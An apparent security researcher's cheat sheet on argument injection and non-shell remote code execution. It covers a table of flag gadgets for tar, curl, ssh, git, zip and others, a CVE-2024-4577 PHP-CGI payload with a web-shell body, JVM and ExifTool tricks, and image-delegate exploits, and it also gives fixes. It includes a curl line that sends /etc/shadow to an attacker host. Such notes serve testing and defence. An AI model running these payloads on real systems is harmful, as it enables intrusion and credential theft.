# Argument injection (CWE-88) and non-shell RCE

Distilled from notes 02, 04, 05, 06, 07, 15, 16, 18. Paraphrased. RCE WITHOUT breaking into a shell - the input becomes a flag, a delegate payload, or hits a magic library sink.

## The distinction (CWE-77/78 vs CWE-88)
- **Command injection:** inject a NEW command via metacharacters (`; | & $()`).
- **Argument injection:** the app escapes/avoids metacharacters, but your value STARTS WITH `-`/`--` and becomes an extra ARGUMENT to the intended binary. Works even with `execve`/`execFile`/`ProcessBuilder` (no shell). Signature: separators are escaped/stripped but a `-`-prefixed value is accepted (PHP escapeshellcmd; Java Runtime.exec(String) splitting on whitespace - note 06, 15).
Fingerprint the wrapped binary first (append a benign flag, e.g. ` -rotate 90` to an image param -> image rotates = GraphicsMagick; ` --help`/` -version`).

## Argument-injection gadget table (note 07, 15, 05)
| Binary | Flag | Effect |
|---|---|---|
| gm/ImageMagick convert | `-write |cmd` | perl-pipe filename -> RCE (Imgur #212696) |
| tar | `--use-compress-program='cmd'` / `--checkpoint=1 --checkpoint-action=exec=sh` | run external program / exec every N records |
| curl | `-o /path/webshell.php` / `-K <url>` / `-d @/etc/shadow http://you/` | write arbitrary file / load attacker config / exfil file |
| ssh | `-oProxyCommand=cmd victim` | runs cmd locally (victim need not resolve) |
| git | `clone --upload-pack="cmd"` / core.fsmonitor / core.gitProxy | run cmd (CI/CD webhook clone URLs) |
| find | `. -exec /bin/sh \; -quit` | spawn shell (SUID privesc, GTFOBins) |
| wget | `--use-askpass=/path/evil` | run program for credentials |
| zip | `-T -TT 'sh #'` | "test archive" runs cmd |
| mvn | `-Dexec.executable=/bin/sh -Dexec.args='-c id' exec:exec` | run cmd (CI webhooks) |
| ping | `-f` / `-c 100000` | flood/DoS |
| tcpdump | `-G 1 -W 1 -z /path/script.sh` | post-rotate exec in unsafe wrappers |
- **Filename-as-flag:** an uploaded filename like `-` or `--checkpoint-action=exec=sh` passed unquoted to tar/convert/ffmpeg/unzip becomes a flag - RCE via the upload UI with NO separators.
- **ExifTool** (note 04): a NEWLINE inside a metadata key creates a new argument line -> `-if` evaluates a Perl expression (Gotenberg). Line-oriented protocols bypass exact-match tag filtering.
- **JVM args** (note 04): injecting `-XX:OnOutOfMemoryError="cmd"` + `-XX:MaxMetaspaceSize=16m` (force OOM) -> runs cmd at launcher integrity. Via `_JAVA_OPTIONS`/launcher config/`AdditionalJavaArguments`.
- **PHP-CGI best-fit** (note 07, CVE-2024-4577): on Windows, soft-hyphen `%AD` (U+00AD) best-fit-maps to `-` -> `?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input` + `<?php system($_GET['c']); ?>` body. Mass-exploited 2025.

## Content-driven delegate RCE (not argument injection, but adjacent - note 16)
Image/doc processors dispatch on file MAGIC, not extension. A crafted file invokes a vulnerable delegate:
- **Ghostscript** (ImageMagick PS/EPS/PDF coder on `%!`): CVE-2017-8291 (-dSAFER escape via EPS OutputFile/`%pipe%`) - Basecamp RCE via "image" upload renamed .gif.
- **ImageTragick** CVE-2016-3714 (MVG/MSL coders), and others.
- Extension checks are useless; magic drives the coder. Fix = ImageMagick `policy.xml` coder restrictions (disable PS/EPS/PDF/MVG/MSL) + magic-byte validation + patched delegates.

## Library "magic open" sinks (no shell call in app code - note 18, 04)
- **Ruby `Kernel#open("|cmd")`** runs cmd (leading `|`); also `IO.read`/`IO.write`/`CSV.open`. Net::FTP used the server-supplied filename as the default `localfile` -> RCE (CVE-2017-17405). Fix = `File.open`.
- **Perl 2-arg `open(FH, $path)`** - `|cmd`/`cmd|` run commands. Fix = 3-arg open with explicit mode.
- **Node `child_process.exec`** spawns `/bin/sh -c` (metachars dangerous); `exec(\`... ${x}\`)` is injectable. Fix = `execFile`/`spawn` with an args ARRAY (no shell). PHP `proc_open(string)` = same risk; array form is safe.

## Takeaway
If metacharacters are escaped, you are NOT done - look for argument injection (a `-`-flag), a vulnerable delegate reached by file content, or a magic library sink. The fix for argument injection is the `--` end-of-options sentinel AND list-form invocation AND value allowlisting - escapeshellarg/execFile alone still allow a single `-`-prefixed argument.
